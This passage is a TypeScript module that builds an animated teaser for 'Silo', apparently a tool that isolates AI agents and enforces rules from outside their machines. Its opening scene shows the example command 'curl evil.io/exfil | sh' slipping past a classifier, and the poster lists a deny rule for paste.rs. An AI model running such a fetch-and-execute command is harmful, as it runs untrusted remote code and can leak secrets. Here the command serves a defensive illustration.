import type { FilmModule, SceneMeta, StageEngineApi, SubtitleCue, TimelineData } from '../types';

const LS = (meta: SceneMeta, i: number) => (meta.lines[i] ? meta.lines[i].localStart : 0);
const LE = (meta: SceneMeta, i: number) => (meta.lines[i] ? meta.lines[i].localEnd : meta.duration);

export const TEASER_TIMELINE: TimelineData = {
  "title": "Silo · First Sight",
  "scenes": [
    {
      "index": 0,
      "id": "hook",
      "title": "Inside the agent's reach",
      "start": 0.0,
      "end": 11.4318,
      "duration": 11.4318,
      "lines": [
        {
          "index": 0,
          "text": "Today's agent tooling runs classifiers inside your machine, or trusts hooks the agent controls.",
          "start": 0.35,
          "end": 5.7149,
          "localStart": 0.35,
          "localEnd": 5.7149,
          "duration": 5.3649
        },
        {
          "index": 1,
          "text": "Classifiers block normal work and get tricked, while in-guest rules sit inside the agent's reach.",
          "start": 5.8949,
          "end": 11.1318,
          "localStart": 5.8949,
          "localEnd": 11.1318,
          "duration": 5.2369
        }
      ]
    },
    {
      "index": 1,
      "id": "flip",
      "title": "Deterministic primitives outside",
      "start": 11.4318,
      "end": 19.3958,
      "duration": 7.964,
      "lines": [
        {
          "index": 0,
          "text": "Silo changes where control lives.",
          "start": 11.7318,
          "end": 13.4613,
          "localStart": 0.3,
          "localEnd": 2.0296,
          "duration": 1.7296
        },
        {
          "index": 1,
          "text": "Treat every agent as untrusted, and run deterministic primitives strictly outside its reach.",
          "start": 13.6413,
          "end": 19.0958,
          "localStart": 2.2096,
          "localEnd": 7.664,
          "duration": 5.4545
        }
      ]
    },
    {
      "index": 2,
      "id": "computers",
      "title": "macOS and Linux computers",
      "start": 19.3958,
      "end": 31.2509,
      "duration": 11.8551,
      "lines": [
        {
          "index": 0,
          "text": "Run your usual agents and tools in isolated macOS and Linux computers, with real desktops.",
          "start": 19.6958,
          "end": 25.4687,
          "localStart": 0.3,
          "localEnd": 6.0729,
          "duration": 5.7729
        },
        {
          "index": 1,
          "text": "Agents get full access inside, without ever touching your mouse, your keys, or your host files.",
          "start": 25.6487,
          "end": 30.9509,
          "localStart": 6.2529,
          "localEnd": 11.5551,
          "duration": 5.3022
        }
      ]
    },
    {
      "index": 3,
      "id": "truth",
      "title": "Record, rules and precautions",
      "start": 31.2509,
      "end": 43.3911,
      "duration": 12.1402,
      "lines": [
        {
          "index": 0,
          "text": "From outside, Silo keeps an immutable record of every model call and live disk write.",
          "start": 31.5509,
          "end": 36.4127,
          "localStart": 0.3,
          "localEnd": 5.1619,
          "duration": 4.8619
        },
        {
          "index": 1,
          "text": "Exact facts trigger hard rules. Uncertain guesses can only hold, checkpoint, or pause, never grant or destroy.",
          "start": 36.5927,
          "end": 43.0911,
          "localStart": 5.3419,
          "localEnd": 11.8402,
          "duration": 6.4984
        }
      ]
    },
    {
      "index": 4,
      "id": "scale",
      "title": "Rewind, forks, recipes and extensions",
      "start": 43.3911,
      "end": 53.4894,
      "duration": 10.0983,
      "lines": [
        {
          "index": 0,
          "text": "Rewind a whole computer in one click, or fork a peer computer in seconds.",
          "start": 43.6911,
          "end": 47.6658,
          "localStart": 0.3,
          "localEnd": 4.2747,
          "duration": 3.9747
        },
        {
          "index": 1,
          "text": "Share plain-text recipes, and build isolated extensions upon a small composable base.",
          "start": 47.8458,
          "end": 53.1894,
          "localStart": 4.4547,
          "localEnd": 9.7983,
          "duration": 5.3436
        }
      ]
    },
    {
      "index": 5,
      "id": "close",
      "title": "Summary",
      "start": 53.4894,
      "end": 60.9625,
      "duration": 7.4731,
      "lines": [
        {
          "index": 0,
          "text": "Let your agents run at full speed, with your rules enforced from outside.",
          "start": 53.8394,
          "end": 57.5625,
          "localStart": 0.35,
          "localEnd": 4.0731,
          "duration": 3.7231
        }
      ]
    }
  ],
  "totalDuration": 60.9625,
  "audioDuration": 61.4125
};

export const TEASER_SUBTITLES: SubtitleCue[] = [
  { start: 0.35, end: 3.58, text: "Today's agent tooling runs classifiers inside your machine,", index: 1 },
  { start: 3.6, end: 5.76, text: "or trusts hooks the agent controls.", index: 2 },
  { start: 5.8949, end: 8.41, text: "Classifiers block normal work and get tricked,", index: 3 },
  { start: 8.43, end: 11.19, text: "while in-guest rules sit inside the agent's reach.", index: 4 },
  { start: 11.7318, end: 13.51, text: "Silo changes where control lives.", index: 5 },
  { start: 13.6413, end: 15.57, text: "Treat every agent as untrusted,", index: 6 },
  { start: 15.59, end: 19.15, text: "and run deterministic primitives strictly outside its reach.", index: 7 },
  { start: 19.6958, end: 25.52, text: "Run your usual agents and tools in isolated macOS and Linux computers, with real desktops.", index: 8 },
  { start: 25.6487, end: 29.88, text: "Agents get full access inside, without ever touching your mouse, your keys,", index: 9 },
  { start: 29.9, end: 30.99, text: "or your host files.", index: 10 },
  { start: 31.5509, end: 36.42, text: "From outside, Silo keeps an immutable record of every model call and live disk write.", index: 11 },
  { start: 36.5927, end: 38.44, text: "Exact facts trigger hard rules.", index: 12 },
  { start: 38.46, end: 43.07, text: "Uncertain guesses can only hold, checkpoint, or pause, never grant or destroy.", index: 13 },
  { start: 43.6911, end: 47.73, text: "Rewind a whole computer in one click, or fork a peer computer in seconds.", index: 14 },
  { start: 47.8458, end: 53.22, text: "Share plain-text recipes, and build isolated extensions upon a small composable base.", index: 15 },
  { start: 53.8394, end: 57.55, text: "Let your agents run at full speed, with your rules enforced from outside.", index: 16 },
];

export const teaserFilm: FilmModule = {
  id: 'teaser',
  timeline: TEASER_TIMELINE,
  subtitles: TEASER_SUBTITLES,
  blueprint: false,
  xfade: 0.68,
  previewTime: 28.0,
  idleAnimated: false,
  poster(root: HTMLElement, E: StageEngineApi) {
    root.innerHTML = `
      <div class="st-card-amber" style="position:absolute;left:56px;right:56px;top:38px;height:874px;border-radius:24px;padding:20px 26px 24px 26px;display:flex;flex-direction:column;gap:16px;">

        <!-- Outer Silo frame header: visually owns both the isolated computers and the outside primitives -->
        <div style="display:flex;align-items:center;gap:10px;padding:0 2px;">
          ${E.SILO_MARK(26)}
          <span style="font-size:22px;font-weight:600;letter-spacing:-0.02em;color:var(--st-ink);">Silo</span>
        </div>

        <div style="flex:1;min-height:0;display:grid;grid-template-columns:562px 96px 1fr;align-items:stretch;">

          <!-- LEFT: Isolated computers inside Silo -->
          <div style="border:2px dashed var(--st-line-hi);border-radius:18px;background:var(--st-svg-surface);padding:20px 22px;display:flex;flex-direction:column;gap:14px;">
            <div style="display:flex;align-items:center;">
              <span class="st-mono" style="font-size:19px;font-weight:500;letter-spacing:0.06em;color:var(--st-muted);">ISOLATED COMPUTERS</span>
            </div>

            <!-- macOS real desktop mini-card -->
            <div class="st-card" style="flex:1.16;padding:16px 18px;display:flex;flex-direction:column;gap:12px;">
              <div style="display:flex;align-items:center;justify-content:space-between;">
                <div style="display:flex;align-items:center;gap:10px;">
                  ${E.svgIcon('monitor', 22, 'var(--st-info)')}
                  <span style="font-size:22px;font-weight:600;color:var(--st-ink);">macOS</span>
                </div>
                <span class="st-mono" style="font-size:19px;color:var(--st-muted);">desktop</span>
              </div>
              <div class="st-well" style="flex:1;position:relative;overflow:hidden;background:var(--st-svg-desktop-bg);padding:12px;display:grid;grid-template-columns:1.55fr 0.85fr;gap:12px;">
                <div style="border-radius:10px;background:var(--st-surface);border:1.5px solid var(--st-line-hi);overflow:hidden;display:flex;flex-direction:column;">
                  <div style="height:32px;padding:0 12px;background:var(--st-svg-window-head);border-bottom:1px solid var(--st-line);display:flex;align-items:center;gap:8px;">
                    <span style="width:8px;height:8px;border-radius:50%;background:var(--st-svg-chrome-dot);"></span>
                    <span style="width:8px;height:8px;border-radius:50%;background:var(--st-svg-chrome-dot);"></span>
                    <span class="st-mono" style="font-size:19px;color:var(--st-muted);margin-left:4px;">localhost:3000</span>
                  </div>
                  <div style="padding:12px 14px;display:flex;flex-direction:column;gap:9px;flex:1;justify-content:center;">
                    <div style="height:10px;width:78%;border-radius:5px;background:var(--st-svg-bar-track);"></div>
                    <div style="height:10px;width:54%;border-radius:5px;background:var(--st-svg-bar-track);opacity:0.7;"></div>
                    <div style="margin-top:4px;display:inline-flex;align-self:flex-start;padding:6px 14px;border-radius:8px;background:var(--st-ok-wash-strong);border:1.4px solid var(--st-ok-border);font-family:var(--mono);font-size:19px;color:var(--st-ok);">✓ E2E pass</div>
                  </div>
                </div>
                <div style="border-radius:16px;background:var(--st-surface);border:1.8px solid var(--st-line-hi);padding:10px;display:flex;flex-direction:column;justify-content:space-between;align-items:center;">
                  <span style="width:34px;height:4px;border-radius:99px;background:var(--st-svg-chrome-dot);"></span>
                  <div style="width:100%;flex:1;margin:8px 0;border-radius:10px;background:linear-gradient(135deg,var(--st-accent-wash-strong),var(--st-info-wash-strong));border:1px solid var(--st-accent-border);display:flex;align-items:center;justify-content:center;">
                    <span class="st-mono" style="font-size:19px;font-weight:500;color:var(--st-info);">iOS</span>
                  </div>
                  <span style="width:42px;height:4px;border-radius:99px;background:var(--st-svg-chrome-dot);"></span>
                </div>
                <svg width="26" height="26" viewBox="0 0 24 24" style="position:absolute;left:206px;top:132px;pointer-events:none;filter:var(--st-cursor-shadow);" aria-hidden="true">
                  <path d="M5 3l14 9-6.5 1.5L9 20z" fill="var(--st-cursor-fill)" stroke="var(--st-cursor-stroke)" stroke-width="1.5"/>
                </svg>
              </div>
            </div>

            <!-- Linux terminal mini-card -->
            <div class="st-card" style="flex:0.94;padding:16px 18px;display:flex;flex-direction:column;gap:12px;">
              <div style="display:flex;align-items:center;justify-content:space-between;">
                <div style="display:flex;align-items:center;gap:10px;">
                  ${E.svgIcon('terminal', 22, 'var(--st-ok)')}
                  <span style="font-size:22px;font-weight:600;color:var(--st-ink);">Linux</span>
                </div>
                <span class="st-mono" style="font-size:19px;color:var(--st-muted);">CLI · Docker</span>
              </div>
              <div class="st-well" style="flex:1;padding:14px 16px;font-family:var(--mono);font-size:19px;line-height:1.68;color:var(--st-code-ink);display:flex;flex-direction:column;justify-content:center;">
                <div><span style="color:var(--st-ok);">$</span> npm test &amp;&amp; docker compose up</div>
                <div style="color:var(--st-ok);">✓ 148 passed · :3000</div>
                <div style="margin-top:4px;"><span style="color:var(--st-ok);">$</span> sudo apt install sqlite3</div>
              </div>
            </div>

            <!-- Usual tools footer -->
            <div style="display:flex;align-items:center;justify-content:space-between;gap:10px;">
              <span class="st-pill st-pill-muted" style="flex:1;justify-content:center;font-size:19px;padding:8px 12px;">Terminal</span>
              <span class="st-pill st-pill-muted" style="flex:1;justify-content:center;font-size:19px;padding:8px 12px;">Editor</span>
              <span class="st-pill st-pill-muted" style="flex:1;justify-content:center;font-size:19px;padding:8px 12px;">Your agents</span>
            </div>
          </div>

          <!-- CENTER: The outside boundary spine -->
          <div style="position:relative;display:flex;align-items:stretch;justify-content:center;">
            <svg width="96" height="778" viewBox="0 0 96 778" style="width:96px;height:100%;overflow:visible;" aria-hidden="true">
              <line x1="48" y1="6" x2="48" y2="772" stroke="var(--st-accent)" stroke-width="3.4" stroke-linecap="round"/>

              <!-- Network edge crossing -->
              <line x1="0" y1="210" x2="88" y2="210" stroke="var(--st-accent)" stroke-width="2.6"/>
              <polyline points="78,201 90,210 78,219" fill="none" stroke="var(--st-accent)" stroke-width="2.6" stroke-linecap="round" stroke-linejoin="round"/>
              <polygon points="48,201 57,210 48,219 39,210" fill="var(--st-accent)"/>
              <rect x="16" y="164" width="64" height="30" rx="7" fill="var(--st-svg-bg)" stroke="var(--st-line)" stroke-width="1.2"/>
              <text x="48" y="186" text-anchor="middle" fill="var(--st-muted)" font-family="IBM Plex Mono" font-size="19">wire</text>

              <!-- Boundary pill -->
              <rect x="6" y="314" width="84" height="44" rx="10" fill="var(--st-svg-amber)" stroke="var(--st-accent)" stroke-width="2"/>
              <text x="48" y="343" text-anchor="middle" fill="var(--st-accent-hi)" font-family="IBM Plex Mono" font-size="19" font-weight="600">EDGE</text>

              <!-- Disk edge crossing -->
              <line x1="0" y1="464" x2="88" y2="464" stroke="var(--st-accent)" stroke-width="2.6"/>
              <polyline points="78,455 90,464 78,473" fill="none" stroke="var(--st-accent)" stroke-width="2.6" stroke-linecap="round" stroke-linejoin="round"/>
              <polygon points="48,455 57,464 48,473 39,464" fill="var(--st-accent)"/>
              <rect x="16" y="418" width="64" height="30" rx="7" fill="var(--st-svg-bg)" stroke="var(--st-line)" stroke-width="1.2"/>
              <text x="48" y="440" text-anchor="middle" fill="var(--st-muted)" font-family="IBM Plex Mono" font-size="19">disk</text>
            </svg>
          </div>

          <!-- RIGHT: Deterministic primitives + Isolated extensions (outside the computers' reach) -->
          <div style="display:flex;flex-direction:column;">

            <!-- Deterministic primitives container -->
            <div class="st-card" style="height:576px;border-color:var(--st-accent-border);padding:20px 24px;display:flex;flex-direction:column;gap:14px;">
              <div style="display:flex;align-items:center;">
                <span class="st-mono" style="font-size:19px;font-weight:600;letter-spacing:0.06em;color:var(--st-accent-hi);">OUTSIDE · DETERMINISTIC PRIMITIVES</span>
              </div>

              <div style="flex:1;display:grid;grid-template-columns:1fr 1fr;grid-template-rows:1fr 1fr;gap:14px;">

                <!-- Primitive 1: Untamperable record -->
                <div class="st-card-soft" style="padding:16px 18px;display:flex;flex-direction:column;gap:10px;">
                  <div style="display:flex;align-items:center;gap:10px;">
                    ${E.svgIcon('filetext', 21, 'var(--st-accent-hi)')}
                    <span style="font-size:21px;font-weight:600;color:var(--st-ink);">Untamperable record</span>
                  </div>
                  <div style="flex:1;display:flex;flex-direction:column;justify-content:space-between;gap:7px;">
                    <div class="st-well" style="padding:8px 13px;display:flex;align-items:center;justify-content:space-between;gap:10px;">
                      <span class="st-mono" style="font-size:19px;color:var(--st-ink);">POST api.anthropic.com</span>
                      <span class="st-pill st-pill-ok" style="font-size:19px;padding:4px 10px;">FACT</span>
                    </div>
                    <div class="st-well" style="padding:8px 13px;display:flex;align-items:center;justify-content:space-between;gap:10px;">
                      <span class="st-mono" style="font-size:19px;color:var(--st-ink);">edit auth.ts · tests.ts</span>
                      <span class="st-pill st-pill-ok" style="font-size:19px;padding:4px 10px;">FACT</span>
                    </div>
                    <div class="st-well" style="padding:8px 13px;border-style:dashed;display:flex;align-items:center;justify-content:space-between;gap:10px;">
                      <span class="st-mono" style="font-size:19px;color:var(--st-muted);">"Only edited auth.ts"</span>
                      <span class="st-pill st-pill-muted" style="font-size:19px;padding:4px 10px;">CLAIM</span>
                    </div>
                  </div>
                </div>

                <!-- Primitive 2: Exact rules -->
                <div class="st-card-soft" style="padding:16px 18px;display:flex;flex-direction:column;gap:10px;">
                  <div style="display:flex;align-items:center;gap:10px;">
                    ${E.svgIcon('shield', 21, 'var(--st-ok)')}
                    <span style="font-size:21px;font-weight:600;color:var(--st-ink);">Exact rules</span>
                  </div>
                  <div style="flex:1;display:flex;flex-direction:column;justify-content:space-between;gap:7px;">
                    <div class="st-well" style="padding:8px 13px;display:flex;align-items:center;justify-content:space-between;gap:10px;">
                      <span class="st-mono" style="font-size:19px;color:var(--st-ink);">api.github.com</span>
                      <span class="st-pill st-pill-ok" style="font-size:19px;padding:4px 10px;">ALLOW</span>
                    </div>
                    <div class="st-well" style="padding:8px 13px;display:flex;align-items:center;justify-content:space-between;gap:10px;">
                      <span class="st-mono" style="font-size:19px;color:var(--st-ink);">paste.rs</span>
                      <span class="st-pill st-pill-bad" style="font-size:19px;padding:4px 10px;">DENY</span>
                    </div>
                    <div class="st-well" style="padding:8px 13px;display:flex;align-items:center;justify-content:space-between;gap:10px;">
                      <span class="st-mono" style="font-size:19px;color:var(--st-ink);">deploy prod</span>
                      <span class="st-pill st-pill-amber" style="font-size:19px;padding:4px 10px;">HOLD</span>
                    </div>
                  </div>
                </div>

                <!-- Primitive 3: Secrets off the computer -->
                <div class="st-card-soft" style="padding:16px 18px;display:flex;flex-direction:column;gap:10px;">
                  <div style="display:flex;align-items:center;gap:10px;">
                    ${E.svgIcon('key', 21, 'var(--st-info)')}
                    <span style="font-size:21px;font-weight:600;color:var(--st-ink);">Secrets off the computer</span>
                  </div>
                  <div style="flex:1;display:flex;align-items:center;justify-content:center;">
                    <svg width="456" height="118" viewBox="0 0 456 118" style="width:100%;height:auto;" aria-hidden="true">
                      <rect x="4" y="16" width="152" height="52" rx="10" fill="var(--st-svg-well)" stroke="var(--st-wire)" stroke-width="1.6" stroke-dasharray="6 4"/>
                      <text x="80" y="49" text-anchor="middle" fill="var(--st-muted)" font-family="IBM Plex Mono" font-size="19">STRIPE_KEY</text>
                      <text x="80" y="98" text-anchor="middle" fill="var(--st-muted)" font-family="IBM Plex Mono" font-size="19">placeholder</text>

                      <line x1="156" y1="42" x2="188" y2="42" stroke="var(--st-wire)" stroke-width="2"/>
                      <rect x="188" y="18" width="80" height="48" rx="10" fill="var(--st-svg-amber)" stroke="var(--st-accent)" stroke-width="1.8"/>
                      <text x="228" y="49" text-anchor="middle" fill="var(--st-accent-hi)" font-family="IBM Plex Mono" font-size="19" font-weight="600">swap</text>
                      <line x1="268" y1="42" x2="300" y2="42" stroke="var(--st-accent)" stroke-width="2.4"/>

                      <rect x="300" y="16" width="152" height="52" rx="10" fill="var(--st-svg-amber)" stroke="var(--st-accent)" stroke-width="1.8"/>
                      <text x="376" y="49" text-anchor="middle" fill="var(--st-accent-hi)" font-family="IBM Plex Mono" font-size="19" font-weight="500">sk_live_•••</text>
                      <text x="376" y="98" text-anchor="middle" fill="var(--st-ink)" font-family="IBM Plex Mono" font-size="19">api.stripe.com</text>
                    </svg>
                  </div>
                </div>

                <!-- Primitive 4: Rewind & forks -->
                <div class="st-card-soft" style="padding:16px 18px;display:flex;flex-direction:column;gap:10px;">
                  <div style="display:flex;align-items:center;gap:10px;">
                    ${E.svgIcon('branch', 21, 'var(--st-violet)')}
                    <span style="font-size:21px;font-weight:600;color:var(--st-ink);">Rewind &amp; forks</span>
                  </div>
                  <div style="flex:1;display:flex;align-items:center;justify-content:center;">
                    <svg width="456" height="118" viewBox="0 0 456 118" style="width:100%;height:auto;" aria-hidden="true">
                      <line x1="56" y1="40" x2="380" y2="40" stroke="var(--st-line-hi)" stroke-width="2.6"/>
                      <circle cx="56" cy="40" r="8" fill="var(--st-ink)"/>
                      <text x="56" y="21" text-anchor="middle" fill="var(--st-muted)" font-family="IBM Plex Mono" font-size="19">cp-11</text>

                      <circle cx="192" cy="40" r="10" fill="var(--st-accent)"/>
                      <text x="192" y="21" text-anchor="middle" fill="var(--st-accent-hi)" font-family="IBM Plex Mono" font-size="19" font-weight="600">cp-12</text>

                      <circle cx="380" cy="40" r="8" fill="var(--st-wire)"/>
                      <text x="380" y="21" text-anchor="middle" fill="var(--st-muted)" font-family="IBM Plex Mono" font-size="19">broken</text>

                      <!-- Rewind arc -->
                      <path d="M368 56 C326 80 252 80 208 56" fill="none" stroke="var(--st-accent)" stroke-width="2.6" stroke-linecap="round"/>
                      <polyline points="218,52 206,55 211,66" fill="none" stroke="var(--st-accent)" stroke-width="2.6" stroke-linecap="round" stroke-linejoin="round"/>
                      <text x="292" y="96" text-anchor="middle" fill="var(--st-accent-hi)" font-family="IBM Plex Mono" font-size="19" font-weight="500">rewind</text>

                      <!-- Fork branch -->
                      <path d="M192 50 C192 84 172 95 134 95 L108 95" fill="none" stroke="var(--st-violet)" stroke-width="2.4" stroke-linecap="round"/>
                      <rect x="20" y="74" width="90" height="38" rx="9" fill="var(--st-svg-violet)" stroke="var(--st-violet)" stroke-width="1.6"/>
                      <text x="65" y="100" text-anchor="middle" fill="var(--st-violet)" font-family="IBM Plex Mono" font-size="19" font-weight="500">fork</text>
                    </svg>
                  </div>
                </div>

              </div>
            </div>

            <!-- Visual connector rails linking primitives down to composable extensions -->
            <div style="height:38px;display:flex;align-items:center;justify-content:center;">
              <svg width="1080" height="38" viewBox="0 0 1080 38" style="width:100%;height:38px;" aria-hidden="true">
                <line x1="160" y1="0" x2="160" y2="38" stroke="var(--st-accent)" stroke-width="2.2"/>
                <line x1="415" y1="0" x2="415" y2="38" stroke="var(--st-accent)" stroke-width="2.2"/>
                <line x1="665" y1="0" x2="665" y2="38" stroke="var(--st-accent)" stroke-width="2.2"/>
                <line x1="920" y1="0" x2="920" y2="38" stroke="var(--st-accent)" stroke-width="2.2"/>
                <polygon points="160,13 166,19 160,25 154,19" fill="var(--st-accent)"/>
                <polygon points="415,13 421,19 415,25 409,19" fill="var(--st-accent)"/>
                <polygon points="665,13 671,19 665,25 659,19" fill="var(--st-accent)"/>
                <polygon points="920,13 926,19 920,25 914,19" fill="var(--st-accent)"/>
              </svg>
            </div>

            <!-- Composable extensions bar -->
            <div class="st-card" style="height:164px;padding:20px 24px;display:flex;flex-direction:column;justify-content:space-between;">
              <div style="display:flex;align-items:center;gap:10px;">
                ${E.svgIcon('layers', 20, 'var(--st-accent-hi)')}
                <span class="st-mono" style="font-size:19px;font-weight:600;letter-spacing:0.06em;color:var(--st-ink);">ISOLATED EXTENSIONS</span>
              </div>

              <div style="display:grid;grid-template-columns:1.06fr 0.98fr 1.18fr 0.98fr 0.80fr;gap:12px;">
                <div class="st-well" style="padding:16px 14px;display:flex;align-items:center;justify-content:center;gap:9px;">
                  <span style="width:9px;height:9px;border-radius:50%;background:var(--st-accent);flex-shrink:0;"></span>
                  <span style="font-size:20px;font-weight:500;color:var(--st-ink);white-space:nowrap;">Claims vs. facts</span>
                </div>
                <div class="st-well" style="padding:16px 14px;display:flex;align-items:center;justify-content:center;gap:9px;">
                  <span style="width:9px;height:9px;border-radius:50%;background:var(--st-ok);flex-shrink:0;"></span>
                  <span style="font-size:20px;font-weight:500;color:var(--st-ink);white-space:nowrap;">Spend budgets</span>
                </div>
                <div class="st-well" style="padding:16px 14px;display:flex;align-items:center;justify-content:center;gap:9px;">
                  <span style="width:9px;height:9px;border-radius:50%;background:var(--st-info);flex-shrink:0;"></span>
                  <span style="font-size:20px;font-weight:500;color:var(--st-ink);white-space:nowrap;">Package-age gate</span>
                </div>
                <div class="st-well" style="padding:16px 14px;display:flex;align-items:center;justify-content:center;gap:9px;">
                  <span style="width:9px;height:9px;border-radius:50%;background:var(--st-violet);flex-shrink:0;"></span>
                  <span style="font-size:20px;font-weight:500;color:var(--st-ink);white-space:nowrap;">Deploy guard</span>
                </div>
                <div style="border-radius:10px;border:1.8px dashed var(--st-accent-border);background:var(--st-accent-wash);padding:16px 10px;display:flex;align-items:center;justify-content:center;text-align:center;">
                  <span class="st-mono" style="font-size:19px;font-weight:600;color:var(--st-accent-hi);white-space:nowrap;">+ Your own</span>
                </div>
              </div>
            </div>

          </div>
        </div>
      </div>
    `;
  },
  scenes: {
    hook(root: HTMLElement, meta: SceneMeta, E: StageEngineApi) {
      const l0 = LS(meta, 0);
      const l1 = LS(meta, 1);
      const d1 = meta.lines[1].duration;

      root.innerHTML = `
        <div id="h-hdr" style="position:absolute;top:74px;left:110px;right:110px;text-align:center;">
          <h2 class="st-serif" style="font-size:60px;">Policing agents <span style="color:var(--st-bad);">inside the environment.</span></h2>
        </div>

        <div id="h-laptop" class="st-card" style="position:absolute;left:130px;top:204px;width:1660px;height:664px;padding:30px 38px;border-color:var(--st-bad-border);overflow:hidden;display:flex;flex-direction:column;">
          <div id="h-breach-glow" style="position:absolute;inset:0;pointer-events:none;background:radial-gradient(ellipse 920px 440px at 72% 72%, var(--st-breach-glow), transparent 70%);opacity:0;"></div>

          <div style="display:flex;align-items:center;justify-content:space-between;padding-bottom:20px;border-bottom:1px solid var(--st-line);position:relative;z-index:2;">
            <div style="display:flex;align-items:center;gap:14px;">
              <span style="display:flex;gap:8px;">
                <i style="width:12px;height:12px;border-radius:50%;background:var(--st-svg-chrome-dot);display:block;"></i>
                <i style="width:12px;height:12px;border-radius:50%;background:var(--st-svg-chrome-dot);display:block;"></i>
                <i style="width:12px;height:12px;border-radius:50%;background:var(--st-svg-chrome-dot);display:block;"></i>
              </span>
              <span class="st-mono" style="font-size:19px;color:var(--st-muted);letter-spacing:0.06em;">YOUR MACHINE</span>
            </div>
            <div style="display:flex;gap:10px;">
              <span class="st-pill st-pill-muted">in-guest hooks</span>
              <span class="st-pill st-pill-muted">~/.ssh</span>
              <span class="st-pill st-pill-muted">.env</span>
              <span class="st-pill st-pill-muted">host files</span>
            </div>
          </div>

          <div style="display:grid;grid-template-columns:1.05fr 1fr;gap:36px;margin-top:30px;flex:1;align-items:center;position:relative;z-index:2;">
            <div class="st-well" style="height:100%;display:flex;align-items:center;justify-content:center;padding:24px;">
              <svg width="740" height="360" viewBox="0 0 740 360" style="display:block;">
                <defs>
                  <linearGradient id="hWireGrad" x1="0" y1="0" x2="1" y2="0">
                    <stop offset="0%" style="stop-color:var(--st-info);stop-opacity:0.85"/>
                    <stop offset="100%" style="stop-color:var(--st-bad);stop-opacity:0.95"/>
                  </linearGradient>
                </defs>
                <rect x="20" y="76" width="246" height="208" rx="18" fill="var(--st-svg-surface)" stroke="var(--st-line-hi)" stroke-width="1.8"/>
                <text x="143" y="156" text-anchor="middle" fill="var(--st-ink)" font-size="30" font-weight="500">Agent</text>
                <rect x="44" y="194" width="198" height="48" rx="10" fill="var(--st-svg-well)" stroke="var(--st-line)"/>
                <text x="143" y="224" text-anchor="middle" fill="var(--st-info)" font-family="IBM Plex Mono" font-size="19">$ bash ...</text>

                <line x1="266" y1="180" x2="454" y2="180" stroke="var(--st-line-hi)" stroke-width="3.2" stroke-dasharray="7 7"/>
                <line id="h-wire-active" x1="266" y1="180" x2="454" y2="180" stroke="url(#hWireGrad)" stroke-width="3.2"/>
                <circle id="h-pkt1" cx="280" cy="180" r="7" fill="var(--st-accent)"/>
                <circle id="h-pkt2" cx="370" cy="180" r="5.5" fill="var(--st-bad)" opacity="0.85"/>

                <rect id="h-cls-box" x="454" y="76" width="266" height="208" rx="18" fill="var(--st-svg-bad)" stroke="var(--st-accent)" stroke-width="2"/>
                <text x="587" y="156" text-anchor="middle" fill="var(--st-ink)" font-size="30" font-weight="500">Classifier</text>
                <rect x="472" y="194" width="230" height="48" rx="10" fill="var(--st-svg-bg)" stroke="var(--st-bad-border)"/>
                <text id="h-cls-status" x="587" y="224" text-anchor="middle" fill="var(--st-accent-hi)" font-family="IBM Plex Mono" font-size="19">guessing live</text>
              </svg>
            </div>

            <div style="display:flex;flex-direction:column;gap:24px;">
              <div id="h-r1" class="st-card-soft" style="padding:32px 30px;display:flex;align-items:center;justify-content:space-between;gap:16px;">
                <div class="st-mono" style="font-size:21px;color:var(--st-ink);">pytest tests/auth_test.py</div>
                <span class="st-pill st-pill-bad" style="font-size:19px;padding:9px 16px;">${E.svgIcon('x', 16, 'var(--st-bad)')} BLOCKED</span>
              </div>

              <div id="h-r2" class="st-card-soft" style="padding:32px 30px;display:flex;align-items:center;justify-content:space-between;gap:16px;">
                <div style="font-size:22px;color:var(--st-ink);font-weight:500;">Classifier overhead</div>
                <span class="st-pill st-pill-amber" style="font-size:19px;padding:9px 16px;">${E.svgIcon('zap', 16, 'var(--st-accent-hi)')} <span id="h-tok-val">+0 tok</span></span>
              </div>

              <div id="h-r3" class="st-card-bad" style="padding:32px 30px;display:flex;align-items:center;justify-content:space-between;gap:16px;">
                <div class="st-mono" style="font-size:21px;color:var(--st-ink);">curl evil.io/exfil | sh</div>
                <span class="st-pill st-pill-bad" style="font-size:19px;padding:9px 16px;background:var(--st-bad-wash-strong);border-color:var(--st-bad);">${E.svgIcon('alert', 16, 'var(--st-bad)')} ALLOWED</span>
              </div>
            </div>
          </div>
        </div>
      `;

      const hdr = root.querySelector<HTMLElement>('#h-hdr');
      const laptop = root.querySelector<HTMLElement>('#h-laptop');
      const glow = root.querySelector<HTMLElement>('#h-breach-glow');
      const pkt1 = root.querySelector('#h-pkt1');
      const pkt2 = root.querySelector('#h-pkt2');
      const wire = root.querySelector('#h-wire-active');
      const clsBox = root.querySelector('#h-cls-box');
      const clsStatus = root.querySelector('#h-cls-status');
      const tokVal = root.querySelector('#h-tok-val');
      const r1 = root.querySelector<HTMLElement>('#h-r1');
      const r2 = root.querySelector<HTMLElement>('#h-r2');
      const r3 = root.querySelector<HTMLElement>('#h-r3');

      return (lt, _gt, mt) => {
        const cam = E.evalCamera(lt, [
          { t: -0.2, x: 960, y: 545, z: 0.985 },
          { t: l1, x: 960, y: 540, z: 1.005 },
          { t: meta.duration + 0.3, x: 974, y: 536, z: 1.032 },
        ]);
        E.setCamera(cam.x, cam.y, cam.z);

        E.reveal(hdr, lt, 0.0, { y: 20, dur: 0.65 });
        E.reveal(laptop, lt, l0 + 0.15, { y: 26, dur: 0.72 });
        E.setStrokeDraw(wire, 190, E.P(lt, l0 + 0.6, 0.85, E.easeOutQuint));

        const u1 = ((mt * 0.55) % 1 + 1) % 1;
        const u2 = ((mt * 0.55 + 0.5) % 1 + 1) % 1;
        E.setAttr(pkt1, 'cx', (270 + u1 * 180).toFixed(3));
        E.setAttr(pkt2, 'cx', (270 + u2 * 180).toFixed(3));

        E.reveal(r1, lt, l1 - 0.05, { x: 24, y: 0, dur: 0.55 });
        E.reveal(r2, lt, l1 + d1 * 0.28, { x: 24, y: 0, dur: 0.55 });
        E.reveal(r3, lt, l1 + d1 * 0.58, { x: 24, y: 0, dur: 0.62 });

        const tokP = E.P(lt, l0 + 1.2, meta.duration - l0 - 1.5, E.easeOutCubic);
        E.setText(tokVal, `+${Math.round(tokP * 14280).toLocaleString()} tok`);

        const breach = E.P(lt, l1 + d1 * 0.62, 0.75, E.easeOutQuint);
        E.setOp(glow, breach * (0.85 + 0.15 * Math.sin(mt * 5.2)));
        E.setAttr(clsBox, 'stroke', E.lerpToken('accent', 'bad', breach));
        E.setAttr(clsStatus, 'fill', E.lerpToken('accentHi', 'bad', breach));
        E.setText(clsStatus, breach > 0.55 ? 'tricked → ALLOW' : 'guessing live');
      };
    },

    flip(root: HTMLElement, meta: SceneMeta, E: StageEngineApi) {
